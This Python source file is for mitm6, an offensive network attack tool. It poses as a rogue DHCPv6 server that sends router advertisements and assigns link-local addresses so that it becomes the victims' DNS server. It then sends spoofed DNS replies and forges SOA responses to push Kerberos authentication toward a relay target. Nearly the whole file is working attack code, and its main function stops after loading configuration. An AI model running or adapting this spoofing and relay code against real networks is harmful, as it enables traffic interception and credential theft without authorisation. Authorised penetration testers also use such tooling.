import argparse
from fnmatch import fnmatchcase
import ipaddress
import json
import os
import random
import re
import socket
import sys
import tempfile

from scapy.all import ARP, DNS, DNSRR, DNSRRSOA, Ether, IP, IPv6, UDP, conf, get_if_addr, get_if_hwaddr, ls, sniff
from scapy.layers.dhcp6 import (
    DHCP6_Advertise,
    DHCP6_Renew,
    DHCP6_Reply,
    DHCP6_Request,
    DHCP6_Solicit,
    DHCP6OptClientFQDN,
    DHCP6OptClientId,
    DHCP6OptDNSDomains,
    DHCP6OptDNSServers,
    DHCP6OptIA_NA,
    DHCP6OptIAAddress,
    DHCP6OptServerId,
    DUID_LL,
)
from scapy.layers.inet6 import ICMPv6ND_RA
from scapy.sendrecv import sendp
from twisted.internet import reactor, task, threads
from twisted.internet.protocol import DatagramProtocol

try:
    from scapy.arch import in6_getifaddr
except ImportError:
    in6_getifaddr = None

try:
    from scapy.sendrecv import AsyncSniffer
except ImportError:
    AsyncSniffer = None

# Globals
pcdict = {}
arptable = {}
config = None

IPV4_LIKE_RE = re.compile(r'^\d+(?:\.\d+)+(?:/\d+)?$')


def load_arp_cache(path='arp.cache'):
    if not path or not os.path.exists(path):
        return {}
    try:
        with open(path, 'r', encoding='utf-8') as arpcache:
            data = json.load(arpcache)
        if isinstance(data, dict):
            return {str(k): str(v) for k, v in data.items() if isinstance(k, str) and isinstance(v, str)}
        print('Warning: Ignoring %s because it does not contain a JSON object.' % path)
    except (OSError, ValueError) as exc:
        print('Warning: Failed to load ARP cache from %s: %s' % (path, exc))
    return {}


def save_arp_cache(path='arp.cache'):
    if not path:
        return
    directory = os.path.dirname(os.path.abspath(path)) or '.'
    tmp_path = None
    try:
        fd, tmp_path = tempfile.mkstemp(prefix='.arp.cache.', dir=directory)
        with os.fdopen(fd, 'w', encoding='utf-8') as arpcache:
            json.dump(arptable, arpcache)
        os.replace(tmp_path, path)
    except OSError as exc:
        print('Warning: Failed to write ARP cache to %s: %s' % (path, exc))
        if tmp_path and os.path.exists(tmp_path):
            try:
                os.unlink(tmp_path)
            except OSError:
                pass


# Parse an IPv4 address string
def parse_ipv4_address(value):
    if not value:
        return None
    val = str(value).strip()
    if '.' not in val or ':' in val or '/' in val:
        return None
    try:
        return ipaddress.IPv4Address(val)
    except ValueError:
        return None


# Parse an IPv4 address or CIDR network string
def parse_ipv4_network(value):
    if not value:
        return None
    val = str(value).strip()
    if '.' not in val or ':' in val:
        return None
    try:
        return ipaddress.IPv4Network(val, strict=False)
    except ValueError:
        return None


# Parse an IPv6 address string (stripping brackets and zone IDs)
def parse_ipv6_address(value):
    if not value:
        return None
    val = str(value).strip()
    if ':' not in val:
        return None
    if val.startswith('[') and val.endswith(']'):
        val = val[1:-1]
    if '%' in val:
        val = val.split('%', 1)[0]
    try:
        return ipaddress.IPv6Address(val)
    except ValueError:
        return None


# Parse an IPv6 address or CIDR network string (stripping brackets and zone IDs)
def parse_ipv6_network(value):
    if not value:
        return None
    val = str(value).strip()
    if ':' not in val:
        return None
    if val.startswith('[') and val.endswith(']'):
        val = val[1:-1]
    prefix = None
    if '/' in val:
        val, prefix = val.rsplit('/', 1)
    if val.startswith('[') and val.endswith(']'):
        val = val[1:-1]
    if '%' in val:
        val = val.split('%', 1)[0]
    if prefix is not None:
        val = '%s/%s' % (val, prefix)
    try:
        return ipaddress.IPv6Network(val, strict=False)
    except ValueError:
        return None


# Format an IPv4Network or IPv6Network for human-readable output
def format_ip_net(net):
    if net.prefixlen == net.max_prefixlen:
        return str(net.network_address)
    return str(net)


# Backwards-compatible alias
format_ipv6_net = format_ip_net


# Split filter arguments into domain/hostname patterns, IPv4 networks, and IPv6 networks
def parse_filter_list(entries):
    domains = []
    ipv4_nets = []
    ipv6_nets = []
    for entry in entries:
        raw = str(entry).strip()
        if not raw:
            continue
        v6_net = parse_ipv6_network(raw)
        if v6_net is not None:
            ipv6_nets.append(v6_net)
            continue
        if ':' in raw:
            print('Warning: Invalid IPv6 address or network in filter list: %s' % entry)
            domains.append(raw.lower())
            continue
        v4_net = parse_ipv4_network(raw)
        if v4_net is not None:
            ipv4_nets.append(v4_net)
            continue
        if IPV4_LIKE_RE.match(raw):
            print('Warning: Invalid IPv4 address or network in filter list: %s' % entry)
        domains.append(raw.lower())
    return domains, ipv4_nets, ipv6_nets


def discover_default_interface():
    try:
        if getattr(conf, 'route', None) is not None:
            iface = conf.route.route('0.0.0.0')[0]
            if iface and not str(iface).startswith('lo'):
                return str(iface)
    except Exception:
        pass
    try:
        if getattr(conf, 'route6', None) is not None:
            iface = conf.route6.route('::')[0]
            if iface and not str(iface).startswith('lo'):
                return str(iface)
    except Exception:
        pass
    iface = getattr(conf, 'iface', None)
    if iface and not str(iface).startswith('lo'):
        return str(iface)
    return None


def discover_ipv4_address(iface):
    try:
        addr = get_if_addr(iface)
        if addr and addr != '0.0.0.0':
            return addr
    except Exception:
        pass
    return None


def discover_ipv6_link_local(iface):
    if in6_getifaddr is not None:
        try:
            for addr, _scope, ifname in in6_getifaddr():
                if str(ifname) == str(iface):
                    parsed = parse_ipv6_address(addr)
                    if parsed is not None and parsed.is_link_local:
                        return str(parsed)
        except Exception:
            pass
    try:
        if getattr(conf, 'route6', None) is not None:
            for _net, _plen, _gw, ifname, addrs, _metric in getattr(conf.route6, 'routes', []):
                if str(ifname) == str(iface):
                    for addr in addrs:
                        parsed = parse_ipv6_address(addr)
                        if parsed is not None and parsed.is_link_local:
                            return str(parsed)
    except Exception:
        pass
    return None


def discover_mac_address(iface):
    try:
        mac = get_if_hwaddr(iface)
        if mac and mac != '00:00:00:00:00:00':
            return mac
    except Exception:
        pass
    return None


# Config class - contains runtime config
class Config:
    def __init__(self, args):
        # IP autodiscovery / config override
        if args.interface is None:
            self.default_if = discover_default_interface()
            if not self.default_if:
                print('Error: Could not autodetect a default network interface. Specify one with -i/--interface.')
                sys.exit(1)
        else:
            self.default_if = args.interface

        if args.ipv4 is None:
            self.v4addr = discover_ipv4_address(self.default_if)
        else:
            self.v4addr = args.ipv4

        if args.ipv6 is None:
            self.v6addr = discover_ipv6_link_local(self.default_if)
            if not self.v6addr:
                print(
                    'Error: The interface {0} does not have an IPv6 link-local address assigned. '
                    'Make sure IPv6 is activated on this interface.'.format(self.default_if)
                )
                sys.exit(1)
        else:
            self.v6addr = args.ipv6

        if args.mac is None:
            self.macaddr = discover_mac_address(self.default_if)
            if not self.macaddr:
                print('Error: Could not determine MAC address for interface {0}. Specify one with -m/--mac.'.format(self.default_if))
                sys.exit(1)
        else:
            self.macaddr = args.mac

        if '%' in self.v6addr:
            self.v6addr = self.v6addr[:self.v6addr.index('%')]
        parsed_self_v6 = parse_ipv6_address(self.v6addr)
        if parsed_self_v6 is None:
            print('Error: Invalid IPv6 address specified: {0}'.format(self.v6addr))
            sys.exit(1)
        self.v6addr = str(parsed_self_v6)
        # End IP autodiscovery

        # This is partly static, partly filled in from the autodiscovery above
        self.ipv6prefix = 'fe80::'  # link-local
        self.selfaddr = self.v6addr
        self.selfmac = self.macaddr
        self.ipv6cidr = '64'
        self.selfipv4 = self.v4addr
        self.selfduid = DUID_LL(lladdr=self.macaddr)
        self.selfptr = parsed_self_v6.reverse_pointer + '.'
        self.ipv6noaddr = random.randint(1, 0xFFFE)
        self.ipv6noaddrc = 1

        # Relay target
        if args.relay:
            self.relay = args.relay.lower()
        else:
            self.relay = None

        # DNS allowlist / blocklist options
        self.dns_allowlist, self.dns_ipv4_allowlist, self.dns_ipv6_allowlist = parse_filter_list(args.domain)
        self.dns_blocklist, self.dns_ipv4_blocklist, self.dns_ipv6_blocklist = parse_filter_list(args.blocklist)
        # Hostname (DHCPv6 FQDN) and IP allowlist / blocklist options
        self.host_allowlist, self.host_ipv4_allowlist, self.host_ipv6_allowlist = parse_filter_list(args.host_allowlist)
        self.host_blocklist, self.host_ipv4_blocklist, self.host_ipv6_blocklist = parse_filter_list(args.host_blocklist)

        # Should DHCPv6 queries that do not specify a FQDN be ignored?
        self.ignore_nofqdn = args.ignore_nofqdn

        # Local domain to advertise
        # If no localdomain is specified, use the first non-wildcard domain entry
        if args.localdomain is None:
            non_wildcard = [d for d in self.dns_allowlist if '*' not in d and '?' not in d]
            self.localdomain = non_wildcard[0] if non_wildcard else None
        else:
            self.localdomain = args.localdomain.lower()

        self.arp_cache = getattr(args, 'arp_cache', 'arp.cache')
        self.debug = args.debug
        self.verbose = args.verbose


# Target class - defines the host we are targetting
class Target:
    def __init__(self, mac, host, ipv4=None, ipv6=None):
        self.mac = mac
        if isinstance(host, bytes):
            self.host = host.decode('utf-8', errors='replace')
        else:
            self.host = str(host) if host is not None else ''
        if ipv4 is not None:
            self.ipv4 = ipv4
        else:
            self.ipv4 = arptable.get(mac, '')
        self.ipv6 = set()
        if ipv6 is not None:
            self.add_ipv6(ipv6)

    def add_ipv6(self, addr):
        parsed = addr if isinstance(addr, ipaddress.IPv6Address) else parse_ipv6_address(addr)
        if parsed is not None:
            self.ipv6.add(parsed)

    def __str__(self):
        return 'mac=%s host=%s ipv4=%s' % (self.mac, str(self.host), self.ipv4)

    def __repr__(self):
        return '<Target %s>' % self.__str__()


def get_fqdn(dhcp6packet):
    try:
        fqdn = dhcp6packet[DHCP6OptClientFQDN].fqdn
    except (IndexError, KeyError, AttributeError):
        return ''
    if not fqdn:
        return ''
    if isinstance(fqdn, bytes):
        fqdn = fqdn.decode('utf-8', errors='replace')
    else:
        fqdn = str(fqdn)
    return fqdn.rstrip('.')


def send_dhcp_advertise(p, basep, target):
    if IPv6 not in basep or DHCP6OptClientId not in p or DHCP6OptIA_NA not in p:
        if config.debug or config.verbose:
            print('Ignoring malformed DHCPv6 Solicit from %s: missing required DHCPv6 options' % getattr(basep, 'src', 'unknown'))
        return
    resp = Ether(dst=basep.src) / IPv6(src=config.selfaddr, dst=basep[IPv6].src) / UDP(sport=547, dport=546)
    resp /= DHCP6_Advertise(trid=p.trid)
    # resp /= DHCP6OptPref(prefval = 255)
    resp /= DHCP6OptClientId(duid=p[DHCP6OptClientId].duid)
    resp /= DHCP6OptServerId(duid=config.selfduid)
    resp /= DHCP6OptDNSServers(dnsservers=[config.selfaddr])
    if config.localdomain:
        resp /= DHCP6OptDNSDomains(dnsdomains=[config.localdomain])
    if target.ipv4 != '':
        addr = config.ipv6prefix + target.ipv4.replace('.', ':')
    else:
        if config.ipv6noaddrc > 0xFFFF:
            config.ipv6noaddr = (config.ipv6noaddr % 0xFFFE) + 1
            config.ipv6noaddrc = 1
        addr = config.ipv6prefix + '%x:%x' % (config.ipv6noaddr, config.ipv6noaddrc)
        config.ipv6noaddrc += 1
    target.add_ipv6(addr)
    opt = DHCP6OptIAAddress(preflft=300, validlft=300, addr=addr)
    resp /= DHCP6OptIA_NA(ianaopts=[opt], T1=200, T2=250, iaid=p[DHCP6OptIA_NA].iaid)
    sendp(resp, iface=config.default_if, verbose=False)


def send_dhcp_reply(p, basep):
    if IPv6 not in basep or DHCP6OptClientId not in p or DHCP6OptIA_NA not in p:
        if config.debug or config.verbose:
            print('Ignoring malformed DHCPv6 packet from %s: missing required DHCPv6 options' % getattr(basep, 'src', 'unknown'))
        return None
    resp = Ether(dst=basep.src) / IPv6(src=config.selfaddr, dst=basep[IPv6].src) / UDP(sport=547, dport=546)
    resp /= DHCP6_Reply(trid=p.trid)
    # resp /= DHCP6OptPref(prefval = 255)
    resp /= DHCP6OptClientId(duid=p[DHCP6OptClientId].duid)
    resp /= DHCP6OptServerId(duid=config.selfduid)
    resp /= DHCP6OptDNSServers(dnsservers=[config.selfaddr])
    if config.localdomain:
        resp /= DHCP6OptDNSDomains(dnsdomains=[config.localdomain])
    try:
        opt = p[DHCP6OptIAAddress]
        resp /= DHCP6OptIA_NA(ianaopts=[opt], T1=200, T2=250, iaid=p[DHCP6OptIA_NA].iaid)
        sendp(resp, iface=config.default_if, verbose=False)
        return getattr(opt, 'addr', None)
    except (IndexError, KeyError):
        # Some hosts don't send back this layer for some reason, ignore those
        if config.debug or config.verbose:
            print('Ignoring DHCPv6 packet from %s: Missing DHCP6OptIAAddress layer' % getattr(basep, 'src', 'unknown'))
        return None


def get_dns_client_info(p):
    mac = getattr(p, 'src', None)
    target = pcdict.get(mac) if mac else None
    fqdn = ''
    ipv4_addrs = set()
    ipv6_addrs = set()
    if IPv6 in p:
        src_v6 = parse_ipv6_address(p[IPv6].src)
        if src_v6 is not None:
            ipv6_addrs.add(src_v6)
            if src_v6.ipv4_mapped is not None:
                ipv4_addrs.add(src_v6.ipv4_mapped)
        if target is not None:
            fqdn = target.host
            ipv6_addrs.update(target.ipv6)
            if not target.ipv4 and mac in arptable:
                target.ipv4 = arptable[mac]
            if target.ipv4:
                parsed_v4 = parse_ipv4_address(target.ipv4)
                if parsed_v4 is not None:
                    ipv4_addrs.add(parsed_v4)
            if src_v6 is not None and src_v6.is_link_local:
                target.ipv6.add(src_v6)
        elif mac and mac in arptable:
            parsed_v4 = parse_ipv4_address(arptable[mac])
            if parsed_v4 is not None:
                ipv4_addrs.add(parsed_v4)
    elif IP in p:
        src_v4 = parse_ipv4_address(p[IP].src)
        if src_v4 is not None:
            ipv4_addrs.add(src_v4)
        if target is not None and (not target.ipv4 or target.ipv4 == p[IP].src):
            fqdn = target.host
            ipv6_addrs.update(target.ipv6)
    return fqdn, ipv4_addrs, ipv6_addrs


def send_dns_reply(p):
    if IPv6 in p:
        ip = p[IPv6]
        ip_layer = IPv6(dst=ip.src, src=ip.dst)
    elif IP in p:
        ip = p[IP]
        ip_layer = IP(dst=ip.src, src=ip.dst)
    else:
        return

    if UDP in p:
        sport = p[UDP].sport
        dport = p[UDP].dport
    elif hasattr(ip, 'sport') and hasattr(ip, 'dport'):
        sport = ip.sport
        dport = ip.dport
    else:
        return

    resp = Ether(dst=p.src, src=p.dst) / ip_layer / UDP(dport=sport, sport=dport)
    dns = p[DNS]
    if not dns.qd:
        return
    qd = dns.qd[0] if isinstance(dns.qd, list) else dns.qd
    # Only reply to IN, and to messages that do not contain answers
    if getattr(qd, 'qclass', None) != 1 or dns.qr != 0:
        return

    raw_qname = getattr(qd, 'qname', b'')
    if isinstance(raw_qname, bytes):
        reqname = raw_qname.decode('utf-8', errors='replace')
    else:
        reqname = str(raw_qname)

    fqdn, ipv4_addrs, ipv6_addrs = get_dns_client_info(p)

    # A query
    if qd.qtype == 1:
        if not config.selfipv4:
            return
        rdata = config.selfipv4
    # AAAA query
    elif qd.qtype == 28:
        rdata = config.selfaddr
    # PTR query
    elif qd.qtype == 12:
        # To reply for PTR requests for our own hostname
        # comment the return statement
        return
    # SOA query
    elif qd.qtype == 6 and config.relay:
        if not should_spoof_dns(reqname, ipv6_addrs=ipv6_addrs, fqdn=fqdn, check_domain_allowlist=False, ipv4_addrs=ipv4_addrs):
            if config.verbose or config.debug:
                print('Ignored query for %s from %s' % (reqname, ip.src))
            return
        if dns.opcode == 5:
            if config.verbose or config.debug:
                print('Dynamic update found, refusing it to trigger auth')
            resp /= DNS(id=dns.id, qr=1, qd=dns.qd, ns=dns.ns, opcode=5, rcode=5)
            try:
                sendp(resp, iface=config.default_if, verbose=False)
            except socket.error as exc:
                print('Error sending spoofed DNS')
                print(exc)
        else:
            ar_record = (
                DNSRR(rrname=config.relay, type=1, rclass=1, ttl=300, rdata=config.selfipv4)
                if config.selfipv4
                else DNSRR(rrname=config.relay, type=28, rclass=1, ttl=300, rdata=config.selfaddr)
            )
            resp /= DNS(
                id=dns.id,
                qr=1,
                qd=dns.qd,
                nscount=1,
                arcount=1,
                ancount=1,
                an=DNSRRSOA(rrname=qd.qname, ttl=100, mname='%s.' % config.relay, rname='mitm6', serial=1337, type=qd.qtype),
                ns=DNSRR(rrname=qd.qname, ttl=100, rdata=config.relay, type=2),
                ar=ar_record,
            )
            try:
                sendp(resp, iface=config.default_if, verbose=False)
            except socket.error as exc:
                print('Error sending spoofed DNS')
                print(exc)
            if config.verbose or config.debug:
                print('Sent SOA reply')
        return
    # Not handled
    else:
        return

    if should_spoof_dns(reqname, ipv6_addrs=ipv6_addrs, fqdn=fqdn, ipv4_addrs=ipv4_addrs):
        resp /= DNS(id=dns.id, qr=1, qd=dns.qd, an=DNSRR(rrname=qd.qname, ttl=100, rdata=rdata, type=qd.qtype))
        try:
            sendp(resp, iface=config.default_if, verbose=False)
        except socket.error as exc:
            print('Error sending spoofed DNS')
            print(exc)
            if config.debug:
                ls(resp)
        print('Sent spoofed reply for %s to %s' % (reqname, ip.src))
    else:
        if config.verbose or config.debug:
            print('Ignored query for %s from %s' % (reqname, ip.src))


# Check whether a DNS domain or hostname matches a label-boundary or wildcard pattern
def matches_domain(value, pattern):
    if not value or not pattern:
        return False
    name = str(value).lower().strip('.')
    pat = str(pattern).lower().strip('.')
    if not name or not pat:
        return False
    name_labels = name.split('.')
    pat_labels = pat.split('.')

    if '*' in pat or '?' in pat:
        if len(pat_labels) == 1:
            return any(fnmatchcase(label, pat) for label in name_labels)
        if pat.startswith('*.') and fnmatchcase(name, pat):
            return True
        if len(name_labels) >= len(pat_labels):
            suffix = name_labels[-len(pat_labels):]
            return all(fnmatchcase(nl, pl) for nl, pl in zip(suffix, pat_labels))
        return False

    if len(pat_labels) == 1:
        return pat in name_labels

    return len(name_labels) >= len(pat_labels) and name_labels[-len(pat_labels):] == pat_labels


# Helper function to check whether any element in target_list matches value on DNS label boundaries
def matches_list(value, target_list):
    for test in target_list:
        if matches_domain(value, test):
            return True
    return False


# Helper function to check whether any IPv4 address matches any network in target_nets
def matches_ipv4_list(ipv4_addrs, target_nets):
    if not target_nets or not ipv4_addrs:
        return False
    for addr in ipv4_addrs:
        parsed = addr if isinstance(addr, ipaddress.IPv4Address) else parse_ipv4_address(addr)
        if parsed is None:
            continue
        for net in target_nets:
            if parsed in net:
                return True
    return False


# Helper function to check whether any IPv6 address matches any network in target_nets
def matches_ipv6_list(ipv6_addrs, target_nets):
    if not target_nets or not ipv6_addrs:
        return False
    for addr in ipv6_addrs:
        parsed = addr if isinstance(addr, ipaddress.IPv6Address) else parse_ipv6_address(addr)
        if parsed is None:
            continue
        for net in target_nets:
            if parsed in net:
                return True
    return False


# Extract an IPv6 address encoded in ipv6-literal.net or ip6.arpa DNS names
def extract_dns_ipv6(dnsname):
    if not dnsname:
        return None
    name = str(dnsname).lower().rstrip('.')
    if name.endswith('.ipv6-literal.net'):
        label = name[:-len('.ipv6-literal.net')]
        if 's' in label:
            label = label.split('s', 1)[0]
        return parse_ipv6_address(label.replace('-', ':'))
    if name.endswith('.ip6.arpa'):
        nibbles = name[:-len('.ip6.arpa')].split('.')
        if len(nibbles) == 32 and all(len(n) == 1 for n in nibbles):
            rev = ''.join(reversed(nibbles))
            candidate = ':'.join(rev[i:i + 4] for i in range(0, 32, 4))
            return parse_ipv6_address(candidate)
    return None


# Extract an IPv4 address encoded in in-addr.arpa DNS names
def extract_dns_ipv4(dnsname):
    if not dnsname:
        return None
    name = str(dnsname).lower().rstrip('.')
    if name.endswith('.in-addr.arpa'):
        octets = name[:-len('.in-addr.arpa')].split('.')
        if len(octets) == 4:
            return parse_ipv4_address('.'.join(reversed(octets)))
    return None


# Check host-level allowlist / blocklist (FQDN, IPv4, and IPv6)
def should_spoof_host(fqdn, ipv6_addrs=None, debug_dhcpv6=False, ipv4_addrs=None):
    ipv6_list = list(ipv6_addrs) if ipv6_addrs else []
    ipv4_list = list(ipv4_addrs) if ipv4_addrs else []
    ip_strings = [str(a) for a in ipv4_list] + [str(a) for a in ipv6_list]
    src_desc = fqdn or (', '.join(ip_strings) if ip_strings else 'unknown')

    host_v4_blocklist = getattr(config, 'host_ipv4_blocklist', [])
    host_v4_allowlist = getattr(config, 'host_ipv4_allowlist', [])

    # Blocklist takes precedence over allowlist
    if matches_ipv6_list(ipv6_list, config.host_ipv6_blocklist) or matches_ipv4_list(ipv4_list, host_v4_blocklist):
        if debug_dhcpv6 and config.debug:
            print('Ignoring DHCPv6 packet from %s: IP address matches blocklist' % src_desc)
        return False
    if fqdn and matches_list(fqdn, config.host_blocklist):
        if debug_dhcpv6 and config.debug:
            print('Ignoring DHCPv6 packet from %s: FQDN matches blocklist ' % fqdn)
        return False

    # If any host allowlist exists, host should match at least one allowlist entry
    if config.host_allowlist or config.host_ipv6_allowlist or host_v4_allowlist:
        ip_matched = matches_ipv6_list(ipv6_list, config.host_ipv6_allowlist) or matches_ipv4_list(ipv4_list, host_v4_allowlist)
        fqdn_matched = bool(fqdn) and matches_list(fqdn, config.host_allowlist)
        if not ip_matched and not fqdn_matched:
            if not fqdn and config.host_allowlist:
                return True
            if debug_dhcpv6 and config.debug:
                if not fqdn or ((config.host_ipv6_allowlist or host_v4_allowlist) and not config.host_allowlist):
                    print('Ignoring DHCPv6 packet from %s: IP address not in allowlist' % src_desc)
                else:
                    print('Ignoring DHCPv6 packet from %s: FQDN not in allowlist ' % fqdn)
            return False
    return True


# Should we spoof the queried name?
def should_spoof_dns(dnsname, ipv6_addrs=None, fqdn='', check_domain_allowlist=True, ipv4_addrs=None):
    if not should_spoof_host(fqdn, ipv6_addrs=ipv6_addrs, debug_dhcpv6=False, ipv4_addrs=ipv4_addrs):
        return False

    dns_v4_allowlist = getattr(config, 'dns_ipv4_allowlist', [])
    dns_v4_blocklist = getattr(config, 'dns_ipv4_blocklist', [])
    host_v4_blocklist = getattr(config, 'host_ipv4_blocklist', [])

    # If allowlist exists, queried domain and/or client IP should match
    if check_domain_allowlist and config.dns_allowlist and not matches_list(dnsname, config.dns_allowlist):
        return False
    if config.dns_ipv6_allowlist or dns_v4_allowlist:
        ip_allowed = matches_ipv6_list(ipv6_addrs, config.dns_ipv6_allowlist) or matches_ipv4_list(ipv4_addrs, dns_v4_allowlist)
        if not ip_allowed:
            return False

    # If there are any entries in the blocklist, make sure it does not match against any
    if matches_list(dnsname, config.dns_blocklist):
        return False
    if matches_ipv6_list(ipv6_addrs, config.dns_ipv6_blocklist) or matches_ipv4_list(ipv4_addrs, dns_v4_blocklist):
        return False

    queried_ipv6 = extract_dns_ipv6(dnsname)
    if queried_ipv6 is not None:
        if matches_ipv6_list([queried_ipv6], config.dns_ipv6_blocklist) or matches_ipv6_list([queried_ipv6], config.host_ipv6_blocklist):
            return False
    queried_ipv4 = extract_dns_ipv4(dnsname)
    if queried_ipv4 is not None:
        if matches_ipv4_list([queried_ipv4], dns_v4_blocklist) or matches_ipv4_list([queried_ipv4], host_v4_blocklist):
            return False
    return True


# Should we reply to this host?
def should_spoof_dhcpv6(fqdn, ipv6_addrs=None, ipv4_addrs=None):
    # Check host blocklists / allowlists, and honor --ignore-nofqdn when no FQDN is specified
    if not fqdn and config.ignore_nofqdn:
        if config.debug:
            print('Ignoring DHCPv6 packet: Missing FQDN option')
        return False
    return should_spoof_host(fqdn, ipv6_addrs=ipv6_addrs, debug_dhcpv6=True, ipv4_addrs=ipv4_addrs)


# Get a target object if it exists, otherwise, create it
def get_target(p):
    mac = p.src
    fqdn = get_fqdn(p)
    if mac in pcdict:
        target = pcdict[mac]
        if fqdn and not target.host:
            target.host = fqdn
        if not target.ipv4 and mac in arptable:
            target.ipv4 = arptable[mac]
    else:
        target = Target(mac, fqdn)
        pcdict[mac] = target
    if IPv6 in p:
        target.add_ipv6(p[IPv6].src)
    try:
        if DHCP6OptIAAddress in p:
            target.add_ipv6(p[DHCP6OptIAAddress].addr)
    except (IndexError, KeyError, AttributeError):
        pass
    return target


def get_dhcpv6_ipv6_addrs(p, target):
    addrs = set(target.ipv6)
    if IPv6 in p:
        parsed = parse_ipv6_address(p[IPv6].src)
        if parsed is not None:
            addrs.add(parsed)
    try:
        if DHCP6OptIAAddress in p:
            ia_addr = parse_ipv6_address(p[DHCP6OptIAAddress].addr)
            if ia_addr is not None:
                addrs.add(ia_addr)
    except (IndexError, KeyError, AttributeError):
        pass
    if target.ipv4 != '':
        v4_ll = parse_ipv6_address(config.ipv6prefix + target.ipv4.replace('.', ':'))
        if v4_ll is not None:
            addrs.add(v4_ll)
    return addrs


def get_dhcpv6_ipv4_addrs(target):
    addrs = set()
    if target.ipv4:
        parsed = parse_ipv4_address(target.ipv4)
        if parsed is not None:
            addrs.add(parsed)
    return addrs


# Parse a packet
def parsepacket(p):
    if DHCP6_Solicit in p:
        target = get_target(p)
        if should_spoof_dhcpv6(target.host, get_dhcpv6_ipv6_addrs(p, target), get_dhcpv6_ipv4_addrs(target)):
            send_dhcp_advertise(p[DHCP6_Solicit], p, target)
    if DHCP6_Request in p:
        target = get_target(p)
        if (
            DHCP6OptServerId in p
            and p[DHCP6OptServerId].duid == config.selfduid
            and should_spoof_dhcpv6(target.host, get_dhcpv6_ipv6_addrs(p, target), get_dhcpv6_ipv4_addrs(target))
        ):
            assigned = send_dhcp_reply(p[DHCP6_Request], p)
            if assigned:
                print('IPv6 address %s is now assigned to %s' % (assigned, pcdict[p.src]))
    if DHCP6_Renew in p:
        target = get_target(p)
        if (
            DHCP6OptServerId in p
            and p[DHCP6OptServerId].duid == config.selfduid
            and should_spoof_dhcpv6(target.host, get_dhcpv6_ipv6_addrs(p, target), get_dhcpv6_ipv4_addrs(target))
        ):
            assigned = send_dhcp_reply(p[DHCP6_Renew], p)
            if assigned:
                print('Renew reply sent to %s' % assigned)
    if ARP in p:
        arpp = p[ARP]
        if arpp.op == 2:
            # Arp is-at packet, update internal arp table
            arptable[arpp.hwsrc] = arpp.psrc
    if DNS in p:
        if p.dst == config.selfmac:
            send_dns_reply(p)


def setupFakeDns():
    # We bind to port 53 to prevent ICMP port unreachable packets being sent
    # actual responses are sent by scapy
    sock = socket.socket(socket.AF_INET6, socket.SOCK_DGRAM)
    fulladdr = config.v6addr + '%' + config.default_if
    addrinfo = socket.getaddrinfo(fulladdr, 53, socket.AF_INET6, socket.SOCK_DGRAM)
    sock.bind(addrinfo[0][4])
    sock.setblocking(False)
    # Bind IPv4 as well when an IPv4 address is configured
    sock2 = None
    if config.v4addr:
        sock2 = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        addrinfo = socket.getaddrinfo(config.v4addr, 53, socket.AF_INET, socket.SOCK_DGRAM)
        sock2.bind(addrinfo[0][4])
        sock2.setblocking(False)
    return sock, sock2


def send_ra():
    # Send a Router Advertisement with the "managed" and "other" flag set, which should cause clients to use DHCPv6 and ask us for addresses
    # routerlifetime is set to 0 in order to not advertise ourself as a gateway (RFC4861, section 4.2)
    p = Ether(src=config.selfmac, dst='33:33:00:00:00:01') / IPv6(src=config.selfaddr, dst='ff02::1') / ICMPv6ND_RA(M=1, O=1, routerlifetime=0)
    sendp(p, iface=config.default_if, verbose=False)


# Whether packet capturing should stop
def should_stop(_):
    return not reactor.running


def shutdownnotice(sniffer=None, arp_cache_path='arp.cache'):
    print('')
    if sniffer is not None:
        print('Shutting down packet capture...')
        try:
            if getattr(sniffer, 'running', False):
                sniffer.stop(join=True)
        except Exception:
            pass
    else:
        print('Shutting down packet capture after next packet...')
    save_arp_cache(arp_cache_path)


def print_err(failure):
    print('An error occurred while sending a packet: %s\nNote that root privileges are required to run mitm6' % failure.getErrorMessage())


def format_filter_entries(domains, ipv4_nets, ipv6_nets):
    return list(domains) + [format_ip_net(n) for n in ipv4_nets] + [format_ip_net(n) for n in ipv6_nets]


def build_arg_parser():
    parser = argparse.ArgumentParser(
        description='mitm6 - pwning IPv4 via IPv6\nFor help or reporting issues, visit https://github.com/dirkjanm/mitm6',
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument('-i', '--interface', type=str, metavar='INTERFACE', help='Interface to use (default: autodetect)')
    parser.add_argument('-l', '--localdomain', type=str, metavar='LOCALDOMAIN', help='Domain name to use as DNS search domain (default: use first DNS domain)')
    parser.add_argument('-4', '--ipv4', type=str, metavar='ADDRESS', help='IPv4 address to send packets from (default: autodetect)')
    parser.add_argument('-6', '--ipv6', type=str, metavar='ADDRESS', help='IPv6 link-local address to send packets from (default: autodetect)')
    parser.add_argument('-m', '--mac', type=str, metavar='ADDRESS', help='Custom mac address - probably breaks stuff (default: mac of selected interface)')
    parser.add_argument('-a', '--no-ra', action='store_true', help='Do not advertise ourselves (useful for networks which detect rogue Router Advertisements)')
    parser.add_argument('-r', '--relay', type=str, metavar='TARGET', help='Authentication relay target, will be used as fake DNS server hostname to trigger Kerberos auth')
    parser.add_argument('--arp-cache', type=str, default='arp.cache', metavar='FILE', help='Path to ARP cache JSON file (default: arp.cache)')
    parser.add_argument('-v', '--verbose', action='store_true', help='Show verbose information')
    parser.add_argument('--debug', action='store_true', help='Show debug information')

    filtergroup = parser.add_argument_group('Filtering options')
    filtergroup.add_argument('-d', '--domain', action='append', default=[], metavar='DOMAIN', help='Domain name or IPv4/IPv6 address/subnet to filter DNS queries on (Allowlist principle, multiple can be specified.)')
    filtergroup.add_argument('-b', '--blocklist', '--blacklist', action='append', default=[], metavar='DOMAIN', help='Domain name or IPv4/IPv6 address/subnet to filter DNS queries on (Blocklist principle, multiple can be specified.)')
    filtergroup.add_argument('-hw', '-ha', '--host-allowlist', '--host-whitelist', action='append', default=[], metavar='DOMAIN', help='Hostname (FQDN) or IPv4/IPv6 address/subnet to filter DHCPv6 and DNS queries on (Allowlist principle, multiple can be specified.)')
    filtergroup.add_argument('-hb', '--host-blocklist', '--host-blacklist', action='append', default=[], metavar='DOMAIN', help='Hostname (FQDN) or IPv4/IPv6 address/subnet to filter DHCPv6 and DNS queries on (Blocklist principle, multiple can be specified.)')
    filtergroup.add_argument('--ignore-nofqdn', action='store_true', help='Ignore DHCPv6 queries that do not contain the Fully Qualified Domain Name (FQDN) option.')
    return parser


def main():
    global config
    parser = build_arg_parser()
    args = parser.parse_args()
    arptable.update(load_arp_cache(args.arp_cache))
    config = Config(args)

